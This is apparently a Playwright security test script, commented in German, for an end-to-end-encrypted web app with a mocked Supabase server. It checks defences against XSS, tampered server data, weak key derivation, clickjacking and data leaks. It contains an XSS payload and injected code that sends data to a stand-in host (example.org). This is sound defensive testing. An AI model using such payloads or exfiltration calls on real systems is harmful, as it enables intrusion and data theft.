// Sicherheitstests: Was passiert, wenn Server, Einbettung oder Skripte nicht vertrauenswürdig sind?
// Aufruf: node tests/security.js <Ordner mit index.html (gh-pages)>
const fs = require('fs'), path = require('path'), crypto = require('crypto');
const { chromium } = require('playwright');
const { createMock } = require('./mock-supabase');
const APP = path.resolve(process.argv[2] || '.');
const LOGIN = { email: 'test@example.com', password: 'login-pass' }, ENC = 'verschluesselung-123';
let failed = 0;
const ok = (c, m) => { console.log((c ? '  ✓ ' : '  ✗ ') + m); if (!c) failed++; };

async function device(browser, mock, onReq) {
  const ctx = await browser.newContext({ viewport: { width: 390, height: 800 } });
  await mock.attach(ctx);
  await ctx.route('http://localhost:8200/**', r => {
    const p = new URL(r.request().url()).pathname.slice(1) || 'index.html';
    if (p === 'frame.html') return r.fulfill({ contentType: 'text/html', body: '<iframe src="/" width="380" height="700"></iframe>' });
    const f = path.join(APP, p);
    if (!fs.existsSync(f)) return r.fulfill({ status: 404, body: '' });
    return r.fulfill({ contentType: { '.html': 'text/html; charset=utf-8', '.js': 'text/javascript' }[path.extname(f)] || 'application/octet-stream', body: fs.readFileSync(f) });
  });
  ctx.leaks = 0;
  await ctx.route('https://example.org/**', r => { ctx.leaks++; return r.fulfill({ body: '' }); });   // „fremder Server“, geht nie ins Netz
  const page = await ctx.newPage();
  if (onReq) page.on('request', onReq);
  await page.goto('http://localhost:8200/');
  return { ctx, page };
}
const synced = p => p.waitForFunction(() => /Synchronisiert ✓/.test(document.getElementById('sync').textContent), null, { timeout: 20000 });
async function signIn(p) {
  await p.fill('input[type=email]', LOGIN.email); await p.fill('input[type=password]', LOGIN.password); await p.click('button[type=submit]');
}
async function secret(p, setup) {
  await p.waitForSelector(setup ? 'text=Verschlüsselungspasswort festlegen' : 'h2:has-text("Entsperren")');
  for (const f of await p.locator('input[type=password]').all()) await f.fill(ENC);
  await p.click('button[type=submit]');
}
const poke = async p => { await p.evaluate(() => document.dispatchEvent(new Event('visibilitychange'))); await p.waitForTimeout(900); };

(async () => {
  const browser = await chromium.launch(), mock = createMock(LOGIN), urls = [];
  const A = await device(browser, mock, r => urls.push(r.url()));
  await signIn(A.page); await secret(A.page, true); await A.page.waitForSelector('nav:not([hidden])'); await synced(A.page);
  const before = new Set(mock.rows.keys());
  await A.page.fill('input.amount', '77,77');
  await A.page.locator('.card input[maxlength="120"]').first().fill('<img src=x onerror="window.__xss=1">');
  await A.page.click('button.primary'); await A.page.waitForTimeout(2500); await synced(A.page);
  const id = [...mock.rows.keys()].find(k => !before.has(k));

  console.log('Inhalte');
  ok(await A.page.evaluate(() => !window.__xss && !document.querySelector('#main img')), 'HTML in einer Notiz wird nur als Text angezeigt');
  ok(![...mock.rows.values()].some(r => /77|img|Lebensmittel/.test(Buffer.from(r.payload, 'base64').toString('latin1')) && r.id !== 'meta' && r.payload.includes('77,77')), 'Server sieht keinen Klartext');

  console.log('Manipulierter Server');
  const row = mock.rows.get(id), later = () => new Date(Date.now() + 1000).toISOString().replace('Z', '000+00:00');
  mock.rows.set(id, { ...row, deleted: true, updated_at: later() });
  await poke(A.page);
  ok(await A.page.locator('button.entry', { hasText: '77,77' }).count() === 1, 'gefälschtes Löschkennzeichen löscht keine Ausgabe');
  mock.rows.set(id, { ...row, payload: 'A' + row.payload.slice(1, -8) + 'AAAAAAA=', updated_at: later() });
  await poke(A.page);
  ok(await A.page.locator('button.entry', { hasText: '77,77' }).count() === 1, 'veränderter Inhalt wird verworfen');
  ok(await A.page.locator('#banner', { hasText: 'nicht entschlüsseln' }).count() === 1, 'und gemeldet');
  mock.rows.set(id, { ...row, updated_at: later() });

  const meta = mock.rows.get('meta');
  mock.rows.set('meta', { ...meta, payload: JSON.stringify({ ...JSON.parse(meta.payload), iter: 1 }) });
  const B = await device(browser, mock); await signIn(B.page); await B.page.waitForTimeout(1200);
  ok(await B.page.locator('h2:has-text("Entsperren")').count() === 0, 'zu schwache Schlüsselableitung vom Server wird abgelehnt');
  mock.rows.delete('meta');
  const C = await device(browser, mock); await signIn(C.page); await C.page.waitForTimeout(1200);
  ok(await C.page.locator('text=Verschlüsselungspasswort festlegen').count() === 0, 'fehlende Schlüsseldaten bei vorhandenen Daten: kein neues Passwort');
  mock.rows.set('meta', meta);

  console.log('Browser');
  const html = fs.readFileSync(path.join(APP, 'index.html'), 'utf8');
  const hash = crypto.createHash('sha256').update(html.match(/<script>([\s\S]*?)<\/script>/)[1]).digest('base64');
  ok(html.includes("'sha256-" + hash + "'"), 'CSP-Prüfsumme passt zum Skript (sonst: node tests/csp.js <Ordner>)');
  const inj = await A.page.evaluate(async () => {
    const s = document.createElement('script'); s.textContent = 'window.__inj=1'; document.body.append(s);
    await fetch('https://example.org/x?d=1', { mode: 'no-cors' }).catch(() => {});
    await new Promise(r => { const i = new Image(); i.onload = i.onerror = r; i.src = 'https://example.org/i.png?d=1'; });
    return { inj: !!window.__inj };
  });
  ok(!inj.inj, 'eingeschleustes Skript wird nicht ausgeführt');
  ok(A.ctx.leaks === 0, 'keine Datenübertragung an fremde Server möglich');
  const F = await A.ctx.newPage(); await F.goto('http://localhost:8200/frame.html'); await F.waitForTimeout(1200);
  ok(await F.frames()[1].locator('nav:not([hidden])').count() === 0, 'App läuft nicht eingebettet in fremden Seiten (Clickjacking)');
  await F.close();

  console.log('Abmelden');
  await poke(A.page); await A.page.click('nav button[data-tab="settings"]');
  await A.page.click('button:has-text("Abmelden")'); await A.page.locator('.dlg button:has-text("Abmelden")').click(); await A.page.waitForTimeout(800);
  ok(urls.some(u => /logout\?scope=local/.test(u)), 'meldet nur dieses Gerät ab');
  const left = await A.page.evaluate(() => Object.keys(localStorage));
  ok(!left.some(k => /state|base|session|owner/.test(k)), 'keine Daten bleiben zurück (übrig: ' + left.join(', ') + ')');
  await browser.close();
  console.log(failed ? '\n' + failed + ' Prüfung(en) fehlgeschlagen' : '\nAlle Prüfungen bestanden');
  process.exit(failed ? 1 : 0);
})().catch(e => { console.error(e); process.exit(2); });
